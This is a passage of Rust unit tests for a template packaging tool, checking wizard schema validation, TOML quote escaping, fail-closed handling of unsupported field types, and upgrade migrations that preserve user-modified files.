            b"schema_version = \"1.0\"\nprofile = \"web\"\n\n[[services]]\nid = \"api\"\nlabel = \"API\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author.join("run.json"),
            br#"{"schema_version":"1.0","targets":[{"id":"t","label":"T","command":"pwd","service_idd":"api"}]}"#,
        )
        .unwrap();

        let pkg = g.0.join("bad-m08.tplpkg");
        pack_template_with_options(
            &author,
            &pkg,
            "bad-m08",
            "Bad M08",
            "1.0.0",
            "v1",
            None,
            &TemplatePackOptions {
                clean_skeleton: true,
                extra_managed_paths: vec![],
                include_deploy_managed: false,
                migrations: None,
                ..Default::default()
            },
        )
        .unwrap();

        let prev = preview_template(&pkg).unwrap();
        assert!(
            !prev.recipe_valid && !prev.safe_to_import,
            "preview_template must flag unknown run.json field `service_idd`"
        );
        let dest = g.0.join("dest");
        assert!(import_template(&pkg, &dest, "App").is_err());
        assert!(!dest.exists());
    }

    #[test]
    fn m07_multiline_toml_literal_quote_boundary_escaping() {
        let g = Guard::new("m07-lit-edge");
        let author = g.0.join("author");
        fs::create_dir_all(&author).unwrap();
        atomic_write_bytes(
            &author.join("workspace.toml"),
            concat!(
                "schema_version = \"1.0\"\n",
                "profile = \"web\"\n\n",
                "[[services]]\n",
                "id = \"web\"\n",
                "label = \"Web\"\n",
                "provider = \"mise\"\n",
                "workdir = \".\"\n",
                "[services.extensions]\n",
                "lit_edge = '''prefix {{msg_lit}}'tail'''\n",
                "lit_only = '''{{single_q}}'''\n",
                "lit_adj = '''{{two_q}}{{one_q}}'''\n",
                "lit_trailing = '''end {{one_q}}''''\n",
            )
            .as_bytes(),
        )
        .unwrap();
        atomic_write_bytes(
            &author.join("wizard.schema.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "type": "object",
                "required": ["msg_lit", "single_q", "two_q", "one_q"],
                "properties": {
                    "msg_lit": {"type": "string", "title": "msg_lit", "default": "ok"},
                    "single_q": {"type": "string", "title": "single_q", "default": "ok"},
                    "two_q": {"type": "string", "title": "two_q", "default": "ok"},
                    "one_q": {"type": "string", "title": "one_q", "default": "ok"}
                }
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();

        let pkg = g.0.join("lit-edge.tplpkg");
        pack_template_with_options(
            &author,
            &pkg,
            "lit-edge",
            "Lit Edge",
            "1.0.0",
            "v1",
            None,
            &TemplatePackOptions {
                clean_skeleton: true,
                extra_managed_paths: vec![],
                include_deploy_managed: false,
                migrations: None,
                ..Default::default()
            },
        )
        .unwrap();

        let dest = g.0.join("dest-edge");
        let mut answers = BTreeMap::new();
        answers.insert("msg_lit".into(), "''".into());
        answers.insert("single_q".into(), "'".into());
        answers.insert("two_q".into(), "''".into());
        answers.insert("one_q".into(), "'".into());

        import_template_with_wizard(
            &pkg,
            &dest,
            "Edge App",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: answers,
                ..Default::default()
            },
        )
        .expect("multiline literal quote boundary escaping must produce valid TOML");

        let ws = wpmmcc_env_providers::load_workspace_recipe(&dest)
            .expect("rendered TOML must parse");
        let ext = &ws.services[0].extensions;
        assert_eq!(ext.get("lit_edge").and_then(|v| v.as_str()), Some("prefix '''tail"));
        assert_eq!(ext.get("lit_only").and_then(|v| v.as_str()), Some("'"));
        assert_eq!(ext.get("lit_adj").and_then(|v| v.as_str()), Some("'''"));
        assert_eq!(ext.get("lit_trailing").and_then(|v| v.as_str()), Some("end ''"));
    }

    #[test]
    fn m07_multiline_toml_basic_string_trailing_quotes_state_preservation() {
        let g = Guard::new("m07-basic-trailing-q");
        let author = g.0.join("author");
        fs::create_dir_all(&author).unwrap();
        atomic_write_bytes(
            &author.join("workspace.toml"),
            concat!(
                "schema_version = \"1.0\"\n",
                "profile = \"web\"\n\n",
                "[[services]]\n",
                "id = \"web\"\n",
                "label = \"Web\"\n",
                "provider = \"mise\"\n",
                "workdir = \".\"\n",
                "[services.extensions]\n",
                "first_4q = \"\"\"end {{q}}\"\"\"\"\n",
                "second_after_4q = \"{{msg}}\"\n",
                "first_5q = \"\"\"end {{q}}\"\"\"\"\"\n",
                "third_after_5q = \"{{msg}}\"\n",
                "only_q_4q = \"\"\"{{quote_val}}\"\"\"\"\n",
                "fourth_after_q4 = \"{{msg}}\"\n",
                "only_q_5q = \"\"\"{{quote_val}}\"\"\"\"\"\n",
                "fifth_after_q5 = \"{{msg}}\"\n",
            )
            .as_bytes(),
        )
        .unwrap();
        atomic_write_bytes(
            &author.join("wizard.schema.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "type": "object",
                "required": ["q", "msg", "quote_val"],
                "properties": {
                    "q": {"type": "string", "title": "q", "default": "ok"},
                    "msg": {"type": "string", "title": "msg", "default": "ok"},
                    "quote_val": {"type": "string", "title": "quote_val", "default": "ok"}
                }
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();

        let pkg = g.0.join("basic-trailing.tplpkg");
        pack_template_with_options(
            &author,
            &pkg,
            "basic-trailing",
            "Basic Trailing",
            "1.0.0",
            "v1",
            None,
            &TemplatePackOptions {
                clean_skeleton: true,
                extra_managed_paths: vec![],
                include_deploy_managed: false,
                migrations: None,
                ..Default::default()
            },
        )
        .unwrap();

        let dest = g.0.join("dest-basic-trailing");
        let mut answers = BTreeMap::new();
        answers.insert("q".into(), "ok".into());
        answers.insert("msg".into(), "bad \" quote".into());
        answers.insert("quote_val".into(), "\"".into());

        import_template_with_wizard(
            &pkg,
            &dest,
            "Basic Trailing App",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: answers,
                ..Default::default()
            },
        )
        .expect("multiline basic trailing-quote escaping must produce valid TOML");

        let ws = wpmmcc_env_providers::load_workspace_recipe(&dest)
            .expect("rendered TOML must parse");
        let ext = &ws.services[0].extensions;
        assert_eq!(ext.get("first_4q").and_then(|v| v.as_str()), Some("end ok\""));
        assert_eq!(ext.get("second_after_4q").and_then(|v| v.as_str()), Some("bad \" quote"));
        assert_eq!(ext.get("first_5q").and_then(|v| v.as_str()), Some("end ok\"\""));
        assert_eq!(ext.get("third_after_5q").and_then(|v| v.as_str()), Some("bad \" quote"));
        assert_eq!(ext.get("only_q_4q").and_then(|v| v.as_str()), Some("\"\""));
        assert_eq!(ext.get("fourth_after_q4").and_then(|v| v.as_str()), Some("bad \" quote"));
        assert_eq!(ext.get("only_q_5q").and_then(|v| v.as_str()), Some("\"\"\""));
        assert_eq!(ext.get("fifth_after_q5").and_then(|v| v.as_str()), Some("bad \" quote"));
    }

    #[test]
    fn wizard_schema_constraints_and_visible_when_enforced_and_invalid_regex_rejected() {
        let g = Guard::new("m3b-wiz-schema");

        // 1. Invalid regex in wizard.schema.json MUST be rejected at preview_template time
        let bad_author = g.0.join("bad_author");
        fs::create_dir_all(&bad_author).unwrap();
        atomic_write_bytes(
            &bad_author.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(
            &bad_author.join("wizard.schema.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "fields": [
                    {
                        "key": "slug_code",
                        "title": "Slug Code",
                        "type": "string",
                        "pattern": "[unclosed-regex("
                    }
                ]
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();
        let bad_pkg = g.0.join("bad-regex.tplpkg");
        pack_template_with_options(
            &bad_author,
            &bad_pkg,
            "bad-regex",
            "Bad Regex",
            "1.0.0",
            "v1",
            None,
            &TemplatePackOptions::default(),
        )
        .unwrap();
        let bad_prev = preview_template(&bad_pkg).unwrap();
        assert!(!bad_prev.recipe_valid);
        assert!(!bad_prev.safe_to_import);
        assert!(import_template(&bad_pkg, &g.0.join("bad_dest"), "X").is_err());

        // 2. Valid schema with pattern, min/max length, minimum/maximum, and visible_when
        let ok_author = g.0.join("ok_author");
        fs::create_dir_all(&ok_author).unwrap();
        atomic_write_bytes(
            &ok_author.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"{{app_code}}\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(
            &ok_author.join("wizard.schema.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "steps": [
                    {
                        "id": "s1",
                        "fields": [
                            {
                                "key": "app_code",
                                "title": "App Code",
                                "type": "string",
                                "required": true,
                                "min_length": 3,
                                "max_length": 12,
                                "pattern": "^[a-z][a-z0-9-]+$"
                            },
                            {
                                "key": "replicas",
                                "title": "Replicas",
                                "type": "integer",
                                "default": 2,
                                "minimum": 1,
                                "maximum": 10
                            },
                            {
                                "key": "deploy_mode",
                                "title": "Deploy Mode",
                                "type": "select",
                                "options": ["local", "cloud"],
                                "default": "local"
                            },
                            {
                                "key": "cloud_region",
                                "title": "Cloud Region",
                                "type": "string",
                                "required": true,
                                "visible_when": { "key": "deploy_mode", "equals": "cloud" },
                                "pattern": "^[a-z]{2}-[a-z]+-[0-9]+$"
                            }
                        ]
                    }
                ]
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();
        let ok_pkg = g.0.join("ok-wiz.tplpkg");
        pack_template_with_options(
            &ok_author,
            &ok_pkg,
            "ok-wiz",
            "Ok Wiz",
            "1.0.0",
            "v1",
            None,
            &TemplatePackOptions::default(),
        )
        .unwrap();
        let ok_prev = preview_template(&ok_pkg).unwrap();
        assert!(ok_prev.safe_to_import && ok_prev.recipe_valid);
        assert_eq!(ok_prev.wizard_fields.len(), 4);

        // Hidden `cloud_region` is bypassed when deploy_mode=local
        let mut ans_local = BTreeMap::new();
        ans_local.insert("app_code".into(), "shop-api".into());
        ans_local.insert("replicas".into(), "3".into());
        ans_local.insert("deploy_mode".into(), "local".into());
        let dest_local = g.0.join("dest_local");
        import_template_with_wizard(
            &ok_pkg,
            &dest_local,
            "Local Shop",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: ans_local,
                ..Default::default()
            },
        )
        .unwrap();

        // Visible `cloud_region` enforces required + pattern when deploy_mode=cloud
        let mut ans_cloud_missing = BTreeMap::new();
        ans_cloud_missing.insert("app_code".into(), "shop-api".into());
        ans_cloud_missing.insert("deploy_mode".into(), "cloud".into());
        assert!(
            import_template_with_wizard(
                &ok_pkg,
                &g.0.join("dest_cloud_miss"),
                "Cloud Miss",
                &[],
                &TemplateImportOptions {
                    overwrite: false,
                    require_signature: false,
                    wizard_answers: ans_cloud_missing,
                    ..Default::default()
                },
            )
            .is_err()
        );

        // Pattern, length, and numeric bounds reject invalid values
        let mut ans_bad_bounds = BTreeMap::new();
        ans_bad_bounds.insert("app_code".into(), "AB".into()); // too short + uppercase
        assert!(
            import_template_with_wizard(
                &ok_pkg,
                &g.0.join("dest_bad_len"),
                "Bad Len",
                &[],
                &TemplateImportOptions {
                    overwrite: false,
                    require_signature: false,
                    wizard_answers: ans_bad_bounds,
                    ..Default::default()
                },
            )
            .is_err()
        );
        let mut ans_bad_num = BTreeMap::new();
        ans_bad_num.insert("app_code".into(), "shop-api".into());
        ans_bad_num.insert("replicas".into(), "99".into()); // > maximum 10
        assert!(
            import_template_with_wizard(
                &ok_pkg,
                &g.0.join("dest_bad_num"),
                "Bad Num",
                &[],
                &TemplateImportOptions {
                    overwrite: false,
                    require_signature: false,
                    wizard_answers: ans_bad_num,
                    ..Default::default()
                },
            )
            .is_err()
        );
    }

    #[test]
    fn living_upgrade_rename_and_delete_migrations_preserve_dirty_files_and_checkpoint() {
        let g = Guard::new("m3b-living-mig");
        let author_v1 = g.0.join("author_v1");
        fs::create_dir_all(author_v1.join("deploy")).unwrap();
        atomic_write_bytes(
            &author_v1.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(&author_v1.join("deploy/old-name.yml"), b"version: 1\n").unwrap();
        atomic_write_bytes(&author_v1.join("deploy/obsolete-clean.yml"), b"legacy: clean\n").unwrap();
        atomic_write_bytes(&author_v1.join("deploy/obsolete-dirty.yml"), b"legacy: dirty\n").unwrap();

        let pkg_v1 = g.0.join("mig-v1.tplpkg");
        pack_template_with_options(
            &author_v1,
            &pkg_v1,
            "mig-tpl",
            "MigTpl",
            "1.0.0",
            "v1",
            None,
            &TemplatePackOptions {
                clean_skeleton: true,
                extra_managed_paths: vec![],
                include_deploy_managed: true,
                migrations: None,
                ..Default::default()
            },
        )
        .unwrap();

        let dest = g.0.join("dest");
        import_template(&pkg_v1, &dest, "Mig App").unwrap();
        // User modifies obsolete-dirty.yml locally -> MUST NEVER be silently deleted!
        fs::write(dest.join("deploy/obsolete-dirty.yml"), b"user-customized-keep\n").unwrap();

        // v2 renames deploy/old-name.yml -> deploy/new-name.yml and removes both obsolete-* files
        let author_v2 = g.0.join("author_v2");
        fs::create_dir_all(author_v2.join("deploy")).unwrap();
        atomic_write_bytes(
            &author_v2.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(&author_v2.join("deploy/new-name.yml"), b"version: 2\n").unwrap();

        let pkg_v2 = g.0.join("mig-v2.tplpkg");
        pack_template_with_options(
            &author_v2,
            &pkg_v2,
            "mig-tpl",
            "MigTpl",
            "2.0.0",
            "v2",
            None,
            &TemplatePackOptions {
                clean_skeleton: true,
                extra_managed_paths: vec![],
                include_deploy_managed: true,
                migrations: Some(TemplateMigrations {
                    renames: vec![TemplateRenameRule {
                        from: "deploy/old-name.yml".into(),
                        to: "deploy/new-name.yml".into(),
                    }],
                }),
                ..Default::default()
            },
        )
        .unwrap();

        // Step 1: Upgrade without opt-in -> surfaces pending_renames & removed_managed_paths, deletes/renames NOTHING
        let upg1 = upgrade_template(&dest, &pkg_v2).unwrap();
        assert!(!upg1.fully_applied);
        assert!(upg1.safety_checkpoint_id.starts_with("CP-"));
        assert_eq!(upg1.pending_renames.len(), 1);
        assert_eq!(upg1.pending_renames[0].from, "deploy/old-name.yml");
        assert!(upg1.removed_managed_paths.contains(&"deploy/obsolete-clean.yml".to_string()));
        assert!(upg1.removed_managed_paths.contains(&"deploy/obsolete-dirty.yml".to_string()));
        assert!(dest.join("deploy/old-name.yml").is_file());
        assert!(!dest.join("deploy/new-name.yml").exists());
        assert!(dest.join("deploy/obsolete-clean.yml").is_file());
        assert!(dest.join("deploy/obsolete-dirty.yml").is_file());

        // Step 2: Opt-in rename + both deletes WITHOUT accept_conflicts:
        // clean delete succeeds, rename succeeds, dirty obsolete-dirty.yml is STILL preserved!
        let upg2 = upgrade_template_with_options(
            &dest,
            &pkg_v2,
            &TemplateUpgradeOptions {
                accept_conflicts: vec![],
                accept_new_managed_paths: vec![],
                accept_delete_paths: vec![
                    "deploy/obsolete-clean.yml".into(),
                    "deploy/obsolete-dirty.yml".into(),
                ],
                accept_renames: vec!["deploy/old-name.yml->deploy/new-name.yml".into()],
                wizard_answers: BTreeMap::new(),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(!upg2.fully_applied);
        assert!(!dest.join("deploy/old-name.yml").exists());
        assert_eq!(
            fs::read_to_string(dest.join("deploy/new-name.yml")).unwrap(),
            "version: 2\n"
        );
        assert_eq!(upg2.renamed_files.len(), 1);
        assert!(!dest.join("deploy/obsolete-clean.yml").exists());
        assert_eq!(upg2.deleted_files, vec!["deploy/obsolete-clean.yml".to_string()]);
        assert_eq!(
            fs::read_to_string(dest.join("deploy/obsolete-dirty.yml")).unwrap(),
            "user-customized-keep\n"
        );
        assert_eq!(
            upg2.removed_managed_paths,
            vec!["deploy/obsolete-dirty.yml".to_string()]
        );

        // Step 3: Explicit accept_conflicts + accept_delete_paths deletes dirty obsolete-dirty.yml and completes upgrade
        let upg3 = upgrade_template_with_options(
            &dest,
            &pkg_v2,
            &TemplateUpgradeOptions {
                accept_conflicts: vec!["deploy/obsolete-dirty.yml".into()],
                accept_new_managed_paths: vec![],
                accept_delete_paths: vec!["deploy/obsolete-dirty.yml".into()],
                accept_renames: vec![],
                wizard_answers: BTreeMap::new(),
                ..Default::default()
            },
        )
        .unwrap();
        assert!(upg3.fully_applied, "upg3={upg3:?}");
        assert!(!dest.join("deploy/obsolete-dirty.yml").exists());
        let lock_final: TemplateLock =
            serde_json::from_str(&fs::read_to_string(dest.join(TEMPLATE_LOCK_FILE)).unwrap())
                .unwrap();
        assert_eq!(lock_final.template_version, "2.0.0");
        assert!(lock_final.removed_managed_paths.is_empty());
        assert!(lock_final.pending_renames.is_empty());
    }

    #[test]
    fn r08_strict_number_boolean_validation_and_hidden_conditional_fields_stripped_on_import_and_upgrade()
    {
        let g = Guard::new("r08-num-bool-hidden");
        let author = g.0.join("author");
        fs::create_dir_all(author.join("deploy")).unwrap();
        atomic_write_bytes(
            &author.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author.join("AGENTS.md"),
            b"# App {{project_name}}\nmode={{deploy_mode}}\nregion={{cloud_region}}\nreplicas={{cloud_replicas}}\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author.join("deploy/settings.json"),
            b"{\"ratio\": {{ratio}}, \"enabled\": {{enabled}}, \"mode\": {{deploy_mode}}}\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author.join("wizard.schema.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "type": "object",
                "required": ["ratio", "enabled", "cloud_region"],
                "properties": {
                    "ratio": { "type": "number", "title": "Ratio" },
                    "enabled": { "type": "boolean", "title": "Enabled" },
                    "deploy_mode": {
                        "type": "select",
                        "title": "Deploy Mode",
                        "enum": ["local", "cloud"],
                        "default": "local"
                    },
                    "cloud_region": {
                        "type": "string",
                        "title": "Cloud Region",
                        "pattern": "^[a-z]{2}-[a-z]+-[0-9]+$",
                        "show_if": { "key": "deploy_mode", "equals": "cloud" }
                    },
                    "cloud_replicas": {
                        "type": "integer",
                        "title": "Cloud Replicas",
                        "minimum": 1,
                        "visible_when": { "key": "deploy_mode", "equals": "cloud" }
                    },
                    "cloud_tier": {
                        "type": "string",
                        "title": "Cloud Tier",
                        "show_if": { "key": "cloud_region", "equals": "us-east-1" }
                    }
                }
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();

        let pkg_v1 = g.0.join("r08-v1.tplpkg");
        let pack_opts = TemplatePackOptions {
            clean_skeleton: true,
            extra_managed_paths: vec![],
            include_deploy_managed: true,
            migrations: None,
            ..Default::default()
        };
        pack_template_with_options(
            &author,
            &pkg_v1,
            "r08-tpl",
            "R08",
            "1.0.0",
            "v1",
            None,
            &pack_opts,
        )
        .unwrap();
        let prev = preview_template(&pkg_v1).unwrap();
        assert!(prev.safe_to_import && prev.recipe_valid);

        // 1. `number` without bounds rejects non-numeric and non-finite inputs before any disk write
        for bad_num in ["not-a-number", "NaN", "inf", "-inf", "Infinity"] {
            let dest = g.0.join(format!("dest-bad-num-{bad_num}"));
            let mut ans = BTreeMap::new();
            ans.insert("ratio".into(), bad_num.into());
            ans.insert("enabled".into(), "true".into());
            let err = import_template_with_wizard(
                &pkg_v1,
                &dest,
                "BadNum",
                &[],
                &TemplateImportOptions {
                    overwrite: false,
                    require_signature: false,
                    wizard_answers: ans,
                    ..Default::default()
                },
            )
            .unwrap_err();
            assert!(
                matches!(err, PmError::InvalidParam(_)),
                "bad_num={bad_num}, err={err:?}"
            );
            assert!(!dest.exists(), "bad_num={bad_num} must not write disk");
        }

        // 2. `boolean` strictly accepts only `"true"` / `"false"`
        for bad_bool in ["not-a-boolean", "TRUE", "True", "1", "0", "yes", " true "] {
            let dest = g.0.join(format!("dest-bad-bool-{}", bad_bool.trim()));
            let mut ans = BTreeMap::new();
            ans.insert("ratio".into(), "0.5".into());
            ans.insert("enabled".into(), bad_bool.into());
            let err = import_template_with_wizard(
                &pkg_v1,
                &dest,
                "BadBool",
                &[],
                &TemplateImportOptions {
                    overwrite: false,
                    require_signature: false,
                    wizard_answers: ans,
                    ..Default::default()
                },
            )
            .unwrap_err();
            assert!(
                matches!(err, PmError::InvalidParam(_)),
                "bad_bool={bad_bool}, err={err:?}"
            );
            assert!(!dest.exists(), "bad_bool={bad_bool} must not write disk");
        }

        // 3. Hidden `show_if` / `visible_when` fields: stale/invalid values are ignored AND stripped
        // from rendered files and `.template-lock.json`
        let dest_local = g.0.join("dest-local-hidden");
        let mut ans_local_stale = BTreeMap::new();
        ans_local_stale.insert("ratio".into(), "3.14".into());
        ans_local_stale.insert("enabled".into(), "false".into());
        ans_local_stale.insert("deploy_mode".into(), "local".into());
        ans_local_stale.insert("cloud_region".into(), "INVALID_HIDDEN_REGION!!!".into());
        ans_local_stale.insert("cloud_replicas".into(), "not-an-integer".into());
        ans_local_stale.insert("cloud_tier".into(), "stale-chained".into());
        import_template_with_wizard(
            &pkg_v1,
            &dest_local,
            "Local Hidden",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: ans_local_stale,
                ..Default::default()
            },
        )
        .unwrap();
        let agents_local = fs::read_to_string(dest_local.join("AGENTS.md")).unwrap();
        assert!(
            !agents_local.contains("INVALID_HIDDEN_REGION"),
            "hidden invalid value polluted AGENTS.md: {agents_local}"
        );
        assert!(
            !agents_local.contains("not-an-integer"),
            "hidden invalid integer polluted AGENTS.md: {agents_local}"
        );
        let lock_local: TemplateLock = serde_json::from_str(
            &fs::read_to_string(dest_local.join(TEMPLATE_LOCK_FILE)).unwrap(),
        )
        .unwrap();
        assert!(!lock_local.wizard_answers.contains_key("cloud_region"));
        assert!(!lock_local.wizard_answers.contains_key("cloud_replicas"));
        assert!(!lock_local.wizard_answers.contains_key("cloud_tier"));
        assert_eq!(
            lock_local.wizard_answers.get("ratio").map(String::as_str),
            Some("3.14")
        );
        assert_eq!(
            lock_local.wizard_answers.get("enabled").map(String::as_str),
            Some("false")
        );

        // 4. Visible conditional fields enforce validation on import, and switching back to hidden
        // on upgrade strips previously saved answers from lockfile and rendered output
        let dest_cloud = g.0.join("dest-cloud");
        let mut ans_cloud = BTreeMap::new();
        ans_cloud.insert("ratio".into(), "-0.25".into());
        ans_cloud.insert("enabled".into(), "true".into());
        ans_cloud.insert("deploy_mode".into(), "cloud".into());
        ans_cloud.insert("cloud_region".into(), "us-east-1".into());
        ans_cloud.insert("cloud_replicas".into(), "4".into());
        ans_cloud.insert("cloud_tier".into(), "pro".into());
        import_template_with_wizard(
            &pkg_v1,
            &dest_cloud,
            "Cloud App",
            &[],
            &TemplateImportOptions {
                overwrite: false,
                require_signature: false,
                wizard_answers: ans_cloud,
                ..Default::default()
            },
        )
        .unwrap();
        let lock_cloud: TemplateLock = serde_json::from_str(
            &fs::read_to_string(dest_cloud.join(TEMPLATE_LOCK_FILE)).unwrap(),
        )
        .unwrap();
        assert_eq!(
            lock_cloud
                .wizard_answers
                .get("cloud_region")
                .map(String::as_str),
            Some("us-east-1")
        );
        assert_eq!(
            lock_cloud
                .wizard_answers
                .get("cloud_replicas")
                .map(String::as_str),
            Some("4")
        );

        let pkg_v2 = g.0.join("r08-v2.tplpkg");
        pack_template_with_options(
            &author,
            &pkg_v2,
            "r08-tpl",
            "R08",
            "2.0.0",
            "v2",
            None,
            &pack_opts,
        )
        .unwrap();
        let mut upg_to_local = BTreeMap::new();
        upg_to_local.insert("deploy_mode".into(), "local".into());
        upgrade_template_with_options(
            &dest_cloud,
            &pkg_v2,
            &TemplateUpgradeOptions {
                wizard_answers: upg_to_local,
                ..Default::default()
            },
        )
        .unwrap();
        let lock_after_upg: TemplateLock = serde_json::from_str(
            &fs::read_to_string(dest_cloud.join(TEMPLATE_LOCK_FILE)).unwrap(),
        )
        .unwrap();
        assert!(!lock_after_upg.wizard_answers.contains_key("cloud_region"));
        assert!(!lock_after_upg.wizard_answers.contains_key("cloud_replicas"));
        assert!(!lock_after_upg.wizard_answers.contains_key("cloud_tier"));
        let agents_after_upg = fs::read_to_string(dest_cloud.join("AGENTS.md")).unwrap();
        assert!(
            !agents_after_upg.contains("us-east-1"),
            "stale hidden cloud_region leaked into upgraded AGENTS.md: {agents_after_upg}"
        );
    }

    #[test]
    fn r09_unsupported_wizard_schema_field_types_and_non_scalar_defaults_fail_closed() {
        let g = Guard::new("r09-unsupported-types");
        let cases: Vec<(&str, serde_json::Value)> = vec![
            (
                "props-array",
                serde_json::json!({
                    "type": "object",
                    "required": ["tags"],
                    "properties": {
                        "tags": { "type": "array", "default": ["a", "b"] }
                    }
                }),
            ),
            (
                "props-object",
                serde_json::json!({
                    "type": "object",
                    "properties": {
                        "meta": { "type": "object", "default": { "k": "v" } }
                    }
                }),
            ),
            (
                "props-unknown-type",
                serde_json::json!({
                    "type": "object",
                    "properties": {
                        "when": { "type": "date" }
                    }
                }),
            ),
            (
                "props-union-type",
                serde_json::json!({
                    "type": "object",
                    "properties": {
                        "opt": { "type": ["string", "null"] }
                    }
                }),
            ),
            (
                "fields-array",
                serde_json::json!({
                    "fields": [
                        { "key": "items", "type": "array", "default": ["x"] }
                    ]
                }),
            ),
            (
                "steps-object",
                serde_json::json!({
                    "steps": [
                        { "id": "s1", "fields": [{ "key": "cfg", "field_type": "object" }] }
                    ]
                }),
            ),
            (
                "non-scalar-default-on-string",
                serde_json::json!({
                    "type": "object",
                    "properties": {
                        "label": { "type": "string", "default": ["a", "b"] }
                    }
                }),
            ),
            (
                "invalid-boolean-default",
                serde_json::json!({
                    "type": "object",
                    "properties": {
                        "flag": { "type": "boolean", "default": "yes" }
                    }
                }),
            ),
            (
                "invalid-integer-default",
                serde_json::json!({
                    "type": "object",
                    "properties": {
                        "count": { "type": "integer", "default": 1.5 }
                    }
                }),
            ),
        ];

        for (label, schema) in cases {
            let author = g.0.join(format!("author-{label}"));
            fs::create_dir_all(&author).unwrap();
            atomic_write_bytes(
                &author.join("workspace.toml"),
                b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
            )
            .unwrap();
            atomic_write_bytes(
                &author.join("wizard.schema.json"),
                serde_json::to_string_pretty(&schema).unwrap().as_bytes(),
            )
            .unwrap();

            let pkg = g.0.join(format!("{label}.tplpkg"));
            pack_template_with_options(
                &author,
                &pkg,
                &format!("r09-{label}"),
                "R09",
                "1.0.0",
                "v1",
                None,
                &TemplatePackOptions::default(),
            )
            .unwrap();

            let prev = preview_template(&pkg).unwrap();
            assert!(
                !prev.recipe_valid && !prev.safe_to_import,
                "case={label} must report recipe_valid=false, safe_to_import=false, got: {prev:?}"
            );
            assert!(
                !prev.safety_warnings.is_empty(),
                "case={label} must include explanatory safety warning"
            );

            let dest = g.0.join(format!("dest-{label}"));
            let err = import_template(&pkg, &dest, "Fail App").unwrap_err();
            assert!(
                matches!(err, PmError::SecurityBlocked(_)),
                "case={label} must fail closed with SecurityBlocked, got: {err:?}"
            );
            assert!(
                !dest.exists(),
                "case={label} must not create destination directory"
            );
        }
    }

    #[test]
    fn r07_bare_typed_placeholders_and_all_json_toml_pre_write_validation_on_import_and_upgrade() {
        let g = Guard::new("r07-typed-bare-and-prewrite");

        // 1. Typed bare placeholders render valid JSON & TOML scalars + safe quoted strings
        let author_ok = g.0.join("author-ok");
        fs::create_dir_all(author_ok.join("deploy")).unwrap();
        atomic_write_bytes(
            &author_ok.join("workspace.toml"),
            b"schema_version = \"1.0\"\nprofile = \"web\"\n[[services]]\nid = \"web\"\nlabel = \"Web\"\nprovider = \"mise\"\nworkdir = \".\"\n",
        )
        .unwrap();
        atomic_write_bytes(
            &author_ok.join("deploy/settings.toml"),
            concat!(
                "replicas = {{replicas}}\n",
                "ratio = {{ratio}}\n",
                "enabled = {{enabled}}\n",
                "title = {{title}}\n",
                "env = {{env}}\n",
                "quoted_num = \"{{replicas}}\"\n",
            )
            .as_bytes(),
        )
        .unwrap();
        atomic_write_bytes(
            &author_ok.join("deploy/settings.json"),
            concat!(
                "{\n",
                "  \"replicas\": {{replicas}},\n",
                "  \"ratio\": {{ratio}},\n",
                "  \"enabled\": {{enabled}},\n",
                "  \"title\": {{title}},\n",
                "  \"env\": {{env}},\n",
                "  \"quoted_num\": \"{{replicas}}\"\n",
                "}\n",
            )
            .as_bytes(),
        )
        .unwrap();
        atomic_write_bytes(
            &author_ok.join("wizard.schema.json"),
            serde_json::to_string_pretty(&serde_json::json!({
                "type": "object",
                "required": ["replicas", "ratio", "enabled", "title", "env"],
                "properties": {
                    "replicas": { "type": "integer", "default": 2 },
                    "ratio": { "type": "number", "default": 0.5 },
                    "enabled": { "type": "boolean", "default": true },
                    "title": { "type": "string", "default": "Demo" },
                    "env": { "type": "select", "enum": ["dev", "prod"], "default": "dev" }
                }
            }))
            .unwrap()
            .as_bytes(),
        )
        .unwrap();

        let pack_opts = TemplatePackOptions {
            clean_skeleton: true,
            extra_managed_paths: vec![],
            include_deploy_managed: true,
            migrations: None,
            ..Default::default()
        };
        let pkg_ok_v1 = g.0.join("ok-v1.tplpkg");
        pack_template_with_options(
            &author_ok,
            &pkg_ok_v1,
            "r07-typed",
            "R07 Typed",
            "1.0.0",
            "v1",
            None,
            &pack_opts,
        )
        .unwrap();

        let dest_ok = g.0.join("dest-ok");
        let mut ans_ok = BTreeMap::new();
        ans_ok.insert("replicas".into(), "4".into());
